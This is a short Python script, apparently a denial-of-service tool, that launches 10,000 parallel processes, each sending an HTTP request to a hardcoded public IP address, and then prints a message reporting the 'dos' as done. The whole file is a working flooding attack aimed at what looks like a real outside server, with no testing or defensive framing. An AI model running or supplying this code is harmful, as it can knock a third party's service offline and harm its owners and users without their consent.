import multiprocessing
import time
import requests

def get_rq():
    e=requests.get("http://184.182.247.242")
    print(e.status_code)

process = []
for x in range(10000):
    ps = multiprocessing.Process(target=get_rq)
    ps.start()
    process.append(ps)
for ps in process:
    ps.join()
t=time.perf_counter()
print("dos don in {} secend ".format(t))